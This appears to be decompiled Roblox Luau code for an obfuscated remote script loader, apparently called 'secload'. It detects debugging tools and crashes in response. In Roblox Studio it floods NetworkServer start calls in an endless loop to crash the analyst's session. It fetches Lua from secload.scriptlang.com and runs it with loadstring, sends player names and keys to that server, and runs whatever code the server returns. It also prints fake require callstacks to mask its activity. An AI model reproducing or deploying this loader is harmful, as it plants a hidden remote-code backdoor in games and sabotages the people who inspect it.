
local v1 = nil

if getgc then
    yUzASSBLUoLk()

    return
elseif debug.getconstants then
    yUzASSBLUoLk()

    return
elseif islclosure then
    yUzASSBLUoLk()
else
    local u2 = v1('\u{183}\23\u{fffd}', 1, 4, '!\u{fffd}(\u{6bb}\15p\u{fffd}`\u{fffd}\u{fffd}\6\27\u{fffd}\u{fffd}\u{fffd}', 47)
    local v3 = v1('\5\u{fffd}\u{fffd}\u{fffd}', 2, 5, '\u{fffd}\0v\u{fffd}X\u{fffd}(\u{fffd}l\u{363}\19H]\u{fffd}\u{fffd}\u{fffd}6', 42)
    local __3 = v1('<\u{fffd}3\u{fffd}', 3, 8, '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}c\u{fffd}~\14?', 23)
    local u5 = getfenv
    local u6 = {
        v1('z\u{fffd}\u{fffd}', 4, 7, '[&\31\u{fffd}\u{fffd}\u{fffd}}\u{fffd}', 34),
        v1('{\u{fffd}\27\u{fffd}', 5, 4, "g\0\u{fffd}o'\u{fffd}\nt\u{fffd}4\u{fffd}\25\3", 43),
        (v1('\u{fffd}\u{fffd}\u{fffd}\u{fffd}', 6, 6, "'\3\u{fffd}\u{fffd}\u{fffd}\17\u{fffd}M\19k~\u{fffd}_\u{7e3}j\1", 22)),
    }
    local u7 = {
        (v1('\u{fffd}/\u{fffd}\\', 7, 5, 'l\u{fffd}\u{fffd}\2\u{fffd}\u{fffd}', 34)),
    }
    local u8 = u5()[v3][__3]
    local u9 = 0

    local function u10()
        yUzASSBLUoLk()
    end

    pcall(function()
        local v11, v12, v13 = pairs(u7)

        while true do
            local u14

            v13, u14 = v11(v12, v13)

            if v13 == nil then
                break
            end

            table.foreach(u6, function(_, p15)
                if u5()[p15] == u5()[u14] then
                    u10()
                end
            end)

            local v16, v17, v18, v19 = u8(u5()[u14], 'als')

            if v16 ~= 0 or v17 == false then
                u10()
            end
            if v18 >= 0 then
                u10()
            end
            if v19 ~= u2 then
                u10()
            end

            local u20 = false
            local v21 = {
                __tostring = function()
                    u20 = true

                    return 589181337
                end,
            }
            local u22 = setmetatable({}, v21)

            pcall(function()
                u5()[u14](u22)
            end)

            if u20 then
                u10()
            end

            table.foreach(u6, function(_, p23)
                local u24 = u5()[p23]
                local u25 = false

                u5()[p23] = function(...)
                    u25 = true

                    return u24(...)
                end

                if u25 then
                    u10()
                end

                u5()[p23] = u24
            end)

            u9 = u9 + 1
        end
    end)

    if u9 == #u7 then
        local v26 = pcall(function()
            settings()
        end)

        if v26 or (game:GetService('RunService'):IsStudio() or UserSettings().GameSettings:InStudioMode() == true) then
            if (function()
                return pcall(function()
                    game:GetService('HttpService'):GetAsync('https://httpbin.org/get')
                end)
            end)() then
                game:GetService('HttpService'):GetAsync('https://secload.scriptlang.com/secload/CheckIsRoblox')
            elseif v26 then
                game:GetService('HttpService').HttpEnabled = true
            end

            local function u29(p27)
                local u28 = false

                task.spawn(function()
                    u29(p27)

                    u28 = true
                end)

                if not u28 then
                    p27()
                end
            end

            local u30 = u29

            while task.wait() do
                for v31 = 1, 1000000 do
                    local u32 = v31

                    task.spawn(function()
                        u30(function()
                            game:GetService('NetworkServer'):start(u32)
                        end)
                    end)
                end
            end

            return error('Script tampering detected.')
        end

        local u33 = game
        local u34 = require
        local _ = newproxy
        local _ = getmetatable
        local v35 = script
        local u36 = [[99DXPl8lZjmjK9Ah4Qca7zZHf4ASBNURQQoz60dKQu3ReY5-2U_BmevcDejOx_vBfmZSPgPMtgrJgEbKQgbBRaIfd01Y_q7wMpvxuZbDEg5vV6qUsW2uENo1BQCWzD0lvP9As3QdwNGFsdAlKGRx4eY57WfO8qtEbn_XFTffgvYUtMii4b2xPCpDplb__od6HZgVj5_KKMs-3RlEBpwTIl7ke1C3pM7Q0dbCdNzv8dAL4exIn9sNiZUftMizyYLZPZ1lrYfqiN-pNSjDI36me9cdRbEBxddSuf6RQ_pFRMfIx3pep2hw4kilWDZma1wm10UCcOPJbln2x13eLfEi5UBl9IrZysXw0kHOUVMP048N0rxw1um_auQ6JiG9vq7ylJHiRW3McyXWkfPGxfEI9DP1TmoBRaZ5nybdOwoz7vIh-r6wKGOcA6b9DeJvjzHzV0T_gMuXF5yRWmJb4Zj9NsLDrfOCHYOz2Y7MlecmAQR-amKrgVrco4_eRjoyDMr82wUsL_2Bl8_SASjlTtLznEqIZKIVz6K45DtiMTFm3qMbe4I8nwrap2fl9pBYeXApamozw0zcofiNoufg3vUWRH3xKRewUcusnyxxq8OIQnNgyOimLQftH9LolPHS2jGDre29Wp3pOx9xtrZ4TJNr2U7rU9ptgLNZT6VYnJXgBghkCqLsK1cx_ag4iIFkYEWKdyuNIrtyEHn4y1uUZgud1mjAiXKfR6Xpz7IydUvoHnmRQEk2c6Vry3pcT2tOKzORQTtwoJXMYIOiF8_zi0BwD7vYc6TIKf70jhXqswUC0_8zqe3r51OkCUr2zi9r5Kaqp1Y3zGw-BlyrtwQ_W-k81-wG-uncveCuyIEN8PD1fzMYzhAdOebgJ3rHH_L-K_ZyeSDl1uuhZiIM1WCPAJCJVosCEkeDALXaj2gU2CAiwP-pb1SqJE6Qq_EpjODSnyekDpNdLhTCV4vXV7i0tNKez6WtosgO9fVenvAmdAnF7Gt29e9pVIlQFnaw228AVH2WWrocPOubR6v_LeGMw2Qn6uEAwYXVqk5k9Ct74cs_DnUeRGv962bAL82nehCHk0P-gtqkFh1R6UTRo-UkeqU17OyPqzuKB5d2gmLa4oKUhoRGAu-mK8WXU0nZ3RvTrsonz9o_fVsjEy2pNmQ_yCQ0kEmHuTva-qs-8QBco9mXqX60MgXHl58YNuL7YXJc0LgLJrYSlGAVCytltT1yLZrd_ISjwKxfhf1NqaAqrS26D0WItyHKW6GNe9jWRbB6f5qbng-p3YtK_BUW9TEqlUpVzsPDSirT4cq9R7X8IQgNyQs0HMbY8dL_JQ]]
        local u37 = [[9A0M0pFoYyMd-sIDBErBV_QJuxTUDZ2bpjOVmbc9LAEvk08x43ctVgc7GYexzH99FCnU53PlJScIqG8m36FIxt8Nz7taaUnh2eNeq2XVLpUANHL2nr4EHRPKAHfZJZb_DLWZdA4wYMPicI16FdyJyBJwwk5pf3pWOMmbN3Q__bNyFF9AmChgX8crGQosGCXgRtC-wu0Fly38P4Ui69VxHIRn0WRARePJ7HKz-a5HHz73RBBrgegtwv4tQpcWUHP2pHpe3P6Cb3svfIxJfnk-DRnk_M_gj377SMBT-ykhQK4buYp3Mlc5r6gq7R_smHk9a5njVrf-Rw6x9vyve09x0voPkIv7fKka5w3oMJTHjemWSfpGds_5VGVhVyP3TCUe6PmSTdZLVlnVwKrZScrK0yYfQuPq7i4_DYd2BBUoosIqgs0Y-4h6UrSjdIBxsCzEBSPIyq-WuH5Ipy9qd0T6oDtCkoJMgm3xel7LMppLhm_W_edEKq2R-cNPBPD6ribNRiv8P5AezBMYRWqM66khOcOURATsM3S-j_2aJKuS20yxOZ24N3RkOSsAmr87hcl5kNpA7t4g9UuXQ10ya5MKsjLEkBx7-pb0MZQkzJWzmCdwAII7AOipE8GZSUP8Za8ZaYuTrsp4bL6iCEZ4FhqWW4gUDKLkY1SED-jE7kzI7Ew0xeGyHqhmduMC0dEC5ekJy-5sDyUKkZVmeB-lPhPphRB3AjrbQPbsDxmNaqOitMvP3HqeOdQHm1-2ogOoyBSfd04rmMnNw4DUoMeZeQX-Sz9HNC1YXGCcLKCxyLxWb84h5ABB5lMGLfVRjBOMumJVFlZBHNwyaUU9NgV86Mm2isvr7oWxJPSr07UDNvp4bZGBLBkIbHQStfk52G2WsiEx5_U1ctW6_iNUEG3qP1D01-Q_wfwfTOjs6x684v93lfK82ECAQJy3WIiAl3e77t8DDUeTpjx6rcnSAAMFFp2ARR2CwBUWW-iCtJ2cC1FrqcLDVZzWKaltt5vrrbsb__21OEDB2jQkbNmZhKt8Yy5-oeZWzsFi99uhF-FABnnROH6xBt8F22kszMQgYsfJEikdVokrhpClHvd8nWea-c8d8W_uhuaVazTH-V1WWZfLZPbUVGd7-sMdbqwAq4Tw81UY08YBebItFzzdv1qY2aYdlRgNDossnqKXAUKXNeMCVDQYXE-PUzl_LrPJGUWVb4a0tSubpH71Nac0uGVJEyjuw4RC4Up6xHCgSF4kgDBgTXoijxolMuVfo0JaMmZNMJXdc0UaSq6Scg7YPIBbO58OW95PZG6r_aJDN8dROogUwlTuuBKfydPV5w]]
        local _HttpService = u33:GetService('HttpService')

        local function u39()
            return pcall(function()
                _HttpService:GetAsync('https://httpbin.org/get')
            end)
        end

        local u40 = pcall(function()
            loadstring('print("hi")')
        end) and loadstring or u34(16769961855)

        local function v42()
            if u39() then
                local v41 = _HttpService

                u40(tostring(v41:GetAsync('https://secload.scriptlang.com/deps/Compression.lua')))
            end
        end

        if not (function()
            if u39() then
                local v43 = _HttpService

                u40(tostring(v43:GetAsync('https://secload.scriptlang.com/deps/AES.lua')))
            end
        end)() then
            u34(16128427087)
        end
        if not v42() then
            u34(16661150633)
        end

        local u44 = u34(15828980880)
        local u45 = u34(17118512863)
        local u46 = v35:WaitForChild('Runner'):Clone()

        local function u52(p47)
            local v48 = {}

            for v49 = 1, #p47, 2 do
                local v50 = string.sub(p47, v49, v49 + 1)
                local v51 = tonumber(v50, 16)

                table.insert(v48, v51)
            end

            return v48
        end
        local function u61(p53, p54, p55)
            local v59, v60 = pcall(function()
                local v56 = _HttpService
                local _RequestAsync = v56.RequestAsync
                local v58 = {
                    Url = p53 .. '/secload/IsKeyValid',
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode({
                        SecurityCode = u37,
                        Key = p54,
                    }),
                }

                return _RequestAsync(v56, v58)
            end)

            if v60.StatusCode == 400 or not v59 then
                coroutine.wrap(u44)('Failed to load: ' .. v60.Body, 'warn', p55)

                return false
            else
                coroutine.wrap(u44)('Key found!', 'print', p55)

                return true
            end
        end
        local function u71(p62, _, p63, p64)
            local v65 = u61(p62, p63, p64)

            if not v65 or v65 == false then
                return false
            end

            u52('7afa47ca885bb0568c9ab3baa0e7544865a5e2f97705110c48d3acf4aa299779')

            local v69, v70 = pcall(function()
                local v66 = _HttpService
                local _RequestAsync2 = v66.RequestAsync
                local v68 = {
                    Url = p62 .. '/secload/CheckValidKey',
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode({
                        SecurityCode = u36,
                        Key = p63,
                        RobloxUser = p64.Name,
                    }),
                }

                return _RequestAsync2(v66, v68)
            end)

            if v69 and v70.StatusCode == 200 then
                return v70.Body, 'Private'
            end

            coroutine.wrap(u44)('Failed to load: ' .. v70.Body, 'warn', p64)

            return false
        end
        local function u80(p72, _, p73, p74)
            u52('16daf38c9c1e8f59ab0d136c4db56a19f21af41b6dce16417e5b48b85d340d59')

            local v78, v79 = pcall(function()
                local v75 = _HttpService
                local _RequestAsync3 = v75.RequestAsync
                local v77 = {
                    Url = p72 .. '/secload/publicapi/CheckValidKey',
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode({
                        SecurityCode = u36,
                        Key = p73,
                    }),
                }

                return _RequestAsync3(v75, v77)
            end)

            if v78 and v79.StatusCode == 200 then
                coroutine.wrap(u44)('Key found!', 'print', p74)

                return v79.Body, 'Public'
            else
                coroutine.wrap(u44)('Failed to load: ' .. v79.Body, 'warn', p74)

                return false
            end
        end

        local u81 = {
            16666413482,
            2557359688,
            5944298027,
            5916596870,
            5139065634,
            12157891969,
            3155301605,
            6360833253,
            12246306459,
            6351447281,
            16600792356,
            16469083740,
            16662578374,
            13797313343,
            7000006555,
            10866170318,
            14637623774,
            10728814921,
            12655689038,
            7510592873,
            802100354,
            7001796637,
            7001776161,
            7001767641,
            7001747827,
            7001735742,
            7001634777,
            7001615890,
            7001611536,
            7001607083,
            7001576159,
            7001549903,
            7001539018,
            7001530402,
            7001519543,
            7001496152,
            7001446439,
            7001254432,
            7001248405,
            7001240311,
            7001226707,
            7001218792,
            7001199499,
            7000992290,
            7000957021,
            7000977792,
            7000941483,
            7000929994,
            7000901528,
            7000899241,
            7000878403,
            7000864169,
            7000861971,
            7000850009,
            7000835955,
            7000775284,
            7000763260,
            7000728410,
            7000726246,
            7000660764,
            7000650662,
            7000640575,
            7000637723,
            7000632828,
            7000630441,
            7000627571,
            7000436047,
            7000421320,
            15730478601,
            2555964157,
            11172873454,
            5034863407,
            11390373422,
            7720644326,
            6422837518,
            10611255475,
            6058180303,
            7004742023,
            5225767191,
            10189218393,
            11389289617,
            5390158029,
            6032524768,
            4121814303,
            8036527046,
            6088821526,
            2926381699,
            11263792745,
            10559638407,
            6089562912,
            13482937602,
            15549393756,
            15077089914,
            5448035802,
            15576175297,
            5001982403,
            16444115954,
            6563246176,
            11126053846,
            11387188264,
            12098189994,
            11204133241,
            11381020281,
            12330630959,
            12754540468,
            12797772183,
            11559708274,
            11849854383,
            12241882568,
            11783766052,
            12970656156,
            11669791984,
            12933040327,
            13032244564,
            12502889383,
            13003965569,
            10868847330,
            13056773142,
            12371244692,
            12962723454,
            12288883642,
            12929948920,
            11617156004,
            10323449975,
            10353473189,
            10367345402,
            10494533012,
            10727701239,
            11422183243,
            11748357184,
            11087788839,
            11790410568,
            10697613894,
            10697122680,
            10473967777,
            10367816013,
            10655343955,
            10394191029,
            10680344996,
            10973054119,
            10618235475,
            10713208354,
            12230827135,
            11139177639,
            11019328922,
            11273775887,
            10670169517,
            10587836245,
            11810190870,
            12228695474,
            10876024157,
            10486090327,
            10724328673,
            10516594907,
            11960534075,
            11958564791,
            10543860276,
            11688380028,
            10352323944,
            11226772800,
            10651485360,
            10597767222,
            11958561084,
            9212398098,
            9423280394,
            9444757572,
            9827168561,
            9856922674,
            9882523520,
            10146583089,
            9976385594,
            2166863728,
            3145719339,
            8517780357,
            8871532127,
            9015981918,
            7727084520,
            8357667040,
            7696457117,
            5331689994,
            6885513085,
            5732647165,
            8226826066,
            214265621,
            6647588716,
            6688087277,
            6532555259,
            6540733036,
            6573687482,
            6540310582,
            6504672480,
            6507263365,
            6512983477,
            6521450651,
            6432610330,
            6419709234,
            6458496037,
            6458587643,
            6467910448,
            6468494744,
            6405477005,
            6408834479,
            6410308617,
            6370647507,
            6375478036,
            6376594079,
            6376600735,
            6380636161,
            6333879762,
            6338131815,
            6338640603,
            6350956686,
            6360264754,
            6336656699,
            6394896296,
            6478138550,
            6324372525,
            6317469293,
            6318575285,
            6311385751,
            6275320887,
            2592632278,
            6252398701,
            6255061740,
            6271374121,
            6219663859,
            6233273110,
            6234681582,
            6239246847,
            6246019030,
            6247381419,
            6150094115,
            6160513088,
            6178888159,
            6176311322,
            6178893461,
            6191932742,
            6104150112,
            6092849978,
            6105547260,
            6132764014,
            6142580823,
            5976870608,
            4781464455,
            5997656624,
            6010037178,
            6019418247,
            5921041005,
            5939808279,
            5898847425,
            3499184154,
            4689019964,
            5623252401,
            4050838412,
            2556187004,
            3635554758,
            4766079460,
            5141953231,
            1506132849,
            5389305171,
            5596882778,
            4929117737,
            5643026106,
            5665192807,
            5688012658,
            5709348631,
            3376166769,
            5560551508,
            5735215509,
            5735240452,
            5043272067,
            5565105591,
            3016787357,
            4872350626,
            3628090974,
            5148076962,
            3085463824,
            4830278044,
            30072395,
            4920625917,
            2405788520,
            1868400649,
            2999313837,
            2910596291,
            688694610,
            278481996,
            759112322,
            677779164,
            857927023,
            1636358,
            331554374,
            68997620,
            445133192,
            445177923,
            172732271,
            198494518,
            401134641,
            457096606,
            274132779,
            284055952,
            193064098,
            5978238,
            3675058,
            6138154711,
            5122585110,
            5122368242,
            4908879071,
            5122604090,
            5122490622,
            5122588667,
            5122423532,
            5122503241,
            5122430868,
            5122469137,
            5122511976,
            5122574366,
            5122578017,
            5122562269,
            5122445303,
            5122393207,
            5122581059,
            5122550253,
            5122473271,
            5122553415,
            5122600090,
            5122558061,
            5122611118,
            5122544580,
            5122592685,
            5122458249,
            5122608062,
            5122384823,
            5122596314,
            5122515860,
            5122485927,
            5122409849,
            4737370161,
            5122464138,
            5135034523,
            5135119130,
            5158338342,
            5163174283,
            5163143826,
            4665394711,
            5904852477,
            5902742636,
            5902803821,
            4442010059,
            6138108065,
            5857033951,
            4941303393,
            5375439150,
            5813884741,
            5374654456,
            5813775563,
            4849009825,
            4780399515,
            5813743814,
            3877993170,
            4582024880,
            5300507859,
            3592159943,
            4957436288,
            6027795939,
            4820509464,
            4611972434,
            5251444450,
            6288897134,
            4932480712,
            6213717452,
            7451703549,
            9516005372,
            5093626713,
            8197510991,
            7847390116,
            7792408775,
            9272426628,
            9272083771,
            14094869238,
            12000766530,
            10161721663,
            13480416754,
            11153343719,
            11615010655,
            10132485347,
            13791955521,
            13409349418,
            10750195010,
            13744342514,
            12691024944,
            13730068215,
            15733328548,
            12591886935,
            14496782416,
            14885282303,
            10525396303,
            16303756383,
            6196543947,
            16745602478,
            14681894160,
            8829115974,
            14440139266,
            8085191729,
            16734773744,
            11623650217,
            9744533793,
            10676598255,
            11492044260,
            8249334919,
            9432846393,
            8233835313,
            12267293470,
            11371389695,
            15319674869,
            12708634083,
            16589602585,
            15560881573,
            15491620522,
            3782862658,
            14566635687,
            12175172125,
            9921193999,
            8375420639,
            10447003166,
            8146233359,
            15769842832,
            7510421399,
            7919618035,
            13832579019,
            12621812058,
            8034959299,
            6788546558,
            10736715485,
            16707064550,
            16468679736,
            12691757904,
            13617837596,
            16702974654,
            16516745456,
            14329084597,
            3306802406,
            6665978670,
            10868415384,
            13362490517,
            13149143684,
            14065620799,
            5702244094,
            7252112522,
            10791446752,
            13761549843,
            4528405939,
            5160216694,
            13541223234,
            13426393720,
            13532137994,
            12898696957,
            13473745382,
            13357851158,
            13357852759,
            13357854804,
            13357857399,
            7158847523,
            5705720748,
            14206323960,
            5466852956,
            13864479290,
            13486578567,
            12015898055,
            13585873355,
            7344992580,
            14132764784,
            14164718583,
            7782559495,
            15188743910,
            14987424362,
            14694784585,
            15565947672,
            13944915491,
            10059477467,
            2848219801,
            14512323138,
            14463703157,
            14580326479,
            13331057339,
            9157228005,
            16588185402,
            16603762277,
            16662352420,
            16662335281,
            16517784559,
            16510564928,
            16237417645,
            16413048935,
            16399919917,
            16397229771,
            15439130133,
            14730557652,
            14219170857,
            14057425072,
            13770496456,
            14730678075,
            13666904194,
            14314013653,
            11213747230,
            5972874843,
            9254836590,
            10524955814,
        }

        if pcall(function()
            _HttpService:JSONDecode(_HttpService:GetAsync('https://secload.scriptlang.com/secload/IDs'))
        end) then
            local v82 = _HttpService
            local v83 = _HttpService

            u81 = _HttpService.JSONDecode(v82, _HttpService.GetAsync(v83, 'https://secload.scriptlang.com/secload/IDs')) or u81
        end

        local function u91()
            local u84 = Random.new()
            local u85 = {
                'a',
                'b',
                'c',
                'd',
                'e',
                'f',
                'g',
                'h',
                'i',
                'j',
                'k',
                'l',
                'm',
                'n',
                'o',
                'p',
                'q',
                'r',
                's',
                't',
                'u',
                'v',
                'w',
                'x',
                'y',
                'z',
                '_',
            }

            local function u86()
                return u85[u84:NextInteger(1, #u85)]
            end

            return (function(p87, p88)
                local v89 = ''

                for _ = 1, p87 or 10 do
                    local v90 = u86()

                    if p88 and u84:NextNumber() > 0.5 then
                        v90 = string.upper(v90)
                    end

                    v89 = v89 .. v90
                end

                return v89
            end)(2, false)
        end
        local function u96()
            local v92 = 'Requiring asset %s.\r\nCallstack:\r\nrequired_asset_10524955814.MainModule, line 3 - %s\r\n[string "--FILE SECURED BY YOUR MOM!!!..."], line 3\r\nrequired_asset_10524955814.MainModule, line 3 - %s\r\nrequired_asset_10524955814.MainModule, line 3 - %s\r\n\t'

            for _ = 1, math.random(100, 200)do
                local v93 = u81
                local v94 = u91()

                if math.random(1, 3) > 2 then
                    local v95 = math.random(1, 16) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9) .. math.random(1, 9)

                    print(v92:format(v95, v94, v94, v94))
                else
                    print(v92:format(v93[math.random(1, #v93)], v94, v94, v94))
                end
            end
        end

        local _BindableEvent = Instance.new('BindableEvent')

        _BindableEvent.Event:Connect(function(p98, p99, p100, p101, p102)
            if not (pcall(function()
                u40("print('hi')")
            end) and u40) then
                u34(16769961855)
            end

            local u103 = nil
            local u104 = nil
            local u105 = 'https://secload.scriptlang.com'

            coroutine.wrap(function()
                local v106 = u33:GetService('Players'):FindFirstChild(p100)

                if v106 and (not v106 or v106:IsA('Player')) then
                    if u39() then
                        if p101 then
                            local v107, v108 = u80(u105, p99, p98, v106)

                            u104 = v108
                            u103 = v107

                            if not u103 or u103 == false then
                                return
                            end
                        else
                            local v109, v110 = u71(u105, p99, p98, v106)

                            u104 = v110
                            u103 = v109

                            if not u103 or u103 == false then
                                return
                            end
                        end
                        if p102 then
                            coroutine.wrap(u44)('Executing code...', 'print', v106)
                            coroutine.wrap(u96)()

                            local v111, v112 = pcall(function()
                                u45.RBXMX(u103)
                            end)

                            coroutine.wrap(u96)()

                            if v111 then
                                coroutine.wrap(u44)('Script ran successfully!', 'print', v106)
                            else
                                coroutine.wrap(u44)('Failed to load due to an error: ' .. v112, 'warn', v106)
                            end
                        else
                            u34(u46:Clone())(u103, p99, u104, v106)
                        end
                    else
                        coroutine.wrap(u44)('Failed to load: HttpService not enabled or is ratelimited.', 'warn', v106)
                    end
                else
                    coroutine.wrap(u44)('Failed to load: User not found.', 'warn')

                    return
                end
            end)()
        end)
        table.clear(getfenv())

        return function(p113, p114, p115, p116, p117)
            coroutine.wrap(function()
                _BindableEvent:Fire(p113, p114, p115, p116, p117)
            end)()
        end
    end
end
